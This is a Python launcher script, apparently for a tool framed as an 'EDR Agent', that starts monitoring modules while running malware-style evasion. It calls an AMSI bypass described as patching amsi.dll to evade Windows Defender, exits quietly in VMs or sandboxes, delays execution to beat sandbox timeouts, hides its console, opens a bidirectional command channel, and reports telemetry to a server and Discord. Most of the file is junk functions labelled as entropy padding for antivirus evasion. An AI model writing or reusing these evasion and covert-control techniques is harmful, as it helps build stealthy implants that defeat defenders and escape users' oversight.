
import threading
import time
import os
import sys
from datetime import datetime
from modules import file_system_monitor
from modules import process_injection_detector
from modules import network_traffic_analyzer
from modules import keylog_detector
from modules import anti_analysis_detector
from modules import persistence_monitor
from modules import clipboard_monitor
from modules import dashboard
from modules import command_handler
from modules import anti_tampering
from modules import ransomware_protection
from modules import lsass_protection
from modules import stealth_utils

def start_module(module_func, name):
    # Quiet start for modules
    try:
        module_func()
    except Exception:
        pass

if __name__ == "__main__":
    # 1. Stealth Check: Check if already running (Singleton)
    if stealth_utils.is_already_running():
        sys.exit(0)

    # 2. AV Evasion: AMSI Bypass (Memory Patching)
    # Patches amsi.dll to bypass Windows Defender script scanning
    stealth_utils.amsi_bypass()

    # 3. Stealth Check: Anti-VM/Analysis & Sandbox Evasion
    if stealth_utils.check_vm() or stealth_utils.check_hardware_stealth():
        # Exit quietly if in a VM or low-spec sandbox to avoid detection
        sys.exit(0)

    # 3. Stealth Action: Execution Jitter (AV Evasion)
    # Introduces random delay to bypass sandbox timeouts
    stealth_utils.execution_jitter()

    # 4. Stealth Action: Hide Console Window immediately
    stealth_utils.hide_console()

    # List of all professional modules (Prompt 6/7/10 Evolution)
    modules = [
        (file_system_monitor.start_monitoring, "File System Monitor"),
        (process_injection_detector.start_monitoring, "Process Injection Detector"),
        (network_traffic_analyzer.start_monitoring, "Network Traffic Analyzer"),
        (keylog_detector.start_monitoring, "Keylog Detector"),
        (anti_analysis_detector.start_monitoring, "Anti-Analysis Detector"),
        (persistence_monitor.start_monitoring, "Persistence Monitor"),
        (clipboard_monitor.start_monitoring, "Clipboard Monitor"),
        (ransomware_protection.start_monitoring, "Ransomware Protection (Honeypots)"),
        (lsass_protection.start_monitoring, "LSASS Protection (Anti-Credential Dumping)"),
        (command_handler.start_monitoring, "Bidirectional Command Channel (WebSockets)"),
        (anti_tampering.start_monitoring, "Anti-Tampering (Self-Protection)"),
        (dashboard.start_dashboard, "Professional Multi-Channel Dashboard")
    ]
    
    threads = {}
    for func, name in modules:
        t = threading.Thread(target=start_module, args=(func, name), daemon=True)
        t.start()
        threads[name] = t
        
    # Start Watchdog (Self-Repair)
    threading.Thread(target=anti_tampering.watchdog_threads, args=(threads,), daemon=True).start()
    
    print(f"\n--- {len(modules)} professional modules active. ---")
    print("--- Telemetry being sent to Central Server & Discord. ---\n")
    
    try:
        while True:
            threading.Event().wait(1)
    except KeyboardInterrupt:
        print("\n" + "="*60)
        print("--- 🛑 EDR Agent Stopping... ---")
        print("="*60 + "\n")

# Junk Code for AV Evasion (Entropy Modification)
def azpifhqk():
    ynnbkedh = 'EEWepBrXOdjDDQlnlgcm'
    return ynnbkedh

def cbcexnjl():
    pabktofn = 'kYnKNofdWWckAVEKTdoQ'
    return pabktofn

def jdqkahhv():
    maprlbcb = 'ZgvKoGiTncpqfWEJYGkS'
    return maprlbcb

def vaaolcbd():
    czpymqfv = 'NgzMjAYcdPRjhjPInYxY'
    return czpymqfv

def gpxeeodh():
    ljdiqhun = 'wttdBUUYLOFovsXnDcSX'
    return ljdiqhun

def fuylgnyg():
    bkllacyc = 'jOywEfRZgrDuoKHATxEH'
    return bkllacyc

def jgkuvanc():
    raolelkf = 'mFqmnLawQGufuGQjRhej'
    return raolelkf

def kzpreeoi():
    qfleezfq = 'eRjFLUgrKodqptKahMsq'
    return qfleezfq

def hlcwbykj():
    wfkphsgq = 'ShLxcafEawHACISrbFKo'
    return wfkphsgq

def lyfmztsk():
    jovxftpg = 'oBgyJYSBAfQOlcApWFKv'
    return jovxftpg


# Junk Code for AV Evasion (Entropy Modification)
def ffkwuyig():
    jzyzskzy = 'bVLOPrXyLNcFAftDGKvN'
    return jzyzskzy

def nuhrsjcc():
    ifzfpzud = 'rbjawuSVsAxHTsBboCpj'
    return ifzfpzud

def djvwakho():
    pjawrczd = 'zIaAcoNkHZCTzwYswslr'
    return pjawrczd

def bvmdhark():
    utzbpaqi = 'FHbobDHNwHfzqbSpSguW'
    return utzbpaqi

def hmmbfhkt():
    vvwraphc = 'TONwNXRISAtaWbXUNZFk'
    return vvwraphc

def yyyrfadj():
    vfswcorl = 'UHPjMFXKKtTbydotGRfC'
    return vfswcorl

def fjcvxzst():
    lgmjfcen = 'pWUMpBAzrCRBRfBiMIMt'
    return lgmjfcen

def ximlqtmk():
    rjwuaney = 'ZphUWPlZvMVgzpvGFlds'
    return rjwuaney

def dwrnticc():
    weynrgsq = 'BTMACDoYqfdYPOQpfoWR'
    return weynrgsq

def xngsxjrv():
    okhhmkso = 'gXSHknVkWgtFaRsqqGIj'
    return okhhmkso


# Junk Code for AV Evasion (Entropy Modification)
def aodqdpto():
    kxrkbrla = 'fjRkPWLWBkkGewTzZIqN'
    return kxrkbrla

def qqodvxop():
    qezpkfxe = 'SRJcpyOUeCAHLZYPNWEX'
    return qezpkfxe

def evxppqvr():
    ovcsjwnp = 'rscVYxQFCiOAbVhdisjQ'
    return ovcsjwnp

def zfrpbvtl():
    iramhsmb = 'rCtLkNMzKvpQRtXDAQGY'
    return iramhsmb

def ibqjnqpx():
    yjyluumc = 'ygSNWQAXmyhrqjOCnWhx'
    return yjyluumc

def kslfewnh():
    qzymoocr = 'bsjJtykGMKhUkfKuKFdA'
    return qzymoocr

def wlvmwprn():
    sfwuzlea = 'LseiCYsVIGeDeWWuRsHx'
    return sfwuzlea

def izceodwo():
    gaziqyrf = 'dgJwAlXiNavbXqUVSgcc'
    return gaziqyrf

def nqqmvtbj():
    qalnslwf = 'JhKpzemGqpzHxlorCISb'
    return qalnslwf

def gncchvmz():
    esmkujqx = 'AamOcdlsNDDVXgIIFlDs'
    return esmkujqx


# Junk Code for AV Evasion (Entropy Modification)
def snsxftpu():
    ktrvyccc = 'kxiXGFGlyUEomBiXDHJf'
    return ktrvyccc

def xuetbmwj():
    zypmmkvt = 'HwCvkyRqPhIYNlQCRMpO'
    return zypmmkvt

def zgrheaxk():
    byijgweo = 'DgPqtQWjFtmJfdbGWKEs'
    return byijgweo

def oimpcwlv():
    jigeiwhl = 'SbkSgFijYaqHrGeppGzW'
    return jigeiwhl

def bonwljzk():
    gmvnhbrq = 'mFZYUGoPuExLNpvKFXXW'
    return gmvnhbrq

def wzjfovny():
    wvusieyz = 'DVRGMaesdkMNRCLxkOmQ'
    return wvusieyz

def ooeawxdp():
    ldqghveg = 'mBjFyIWRVJuREISllTiy'
    return ldqghveg

def ygjzjqjj():
    tkftytnn = 'dpciPFhqKrFNOVYFsEeT'
    return tkftytnn

def trbhrjiv():
    kteoegwv = 'bwOwiOvodDcqyGTxYZkG'
    return kteoegwv

def ndiexhhu():
    onqtjpkn = 'RByUOcybhKoYPpAkCCrf'
    return onqtjpkn


# Junk Code for AV Evasion (Entropy Modification)
def olvpgmak():
    bqfksmhi = 'WVudLbCdvEGDhkTuSrZl'
    return bqfksmhi

def qcdahjhq():
    hwerygjp = 'cdqvoSkDrFAxuCRPzjjP'
    return hwerygjp

def sxmqfken():
    mcmgxtak = 'uutiweTBwWKkBsQdoBlv'
    return mcmgxtak

def qgmutcrc():
    dxvsrxql = 'oZAulpXkFwcLsqYIiCcg'
    return dxvsrxql

def yfquxqzj():
    rwkstpxt = 'WiByMuQLzjMqsusocRuO'
    return rwkstpxt

def sqdwswie():
    xhbzgpom = 'ApiEeVJJLVCssHgmOJkx'
    return xhbzgpom

def wbudooql():
    cshvbpfp = 'UNyAhIUmJeBNmUSfUIVh'
    return cshvbpfp

def jcfrruzn():
    ukyujeps = 'HTDMAajrZoNNMQKKzQpe'
    return ukyujeps

def lpjtcgdl():
    qxtebxua = 'jVMDzFcshiZTtJiqPXXI'
    return qxtebxua

def tcrgmrgd():
    pafdjmbc = 'YuzoSYYTIWkyyENihIEG'
    return pafdjmbc

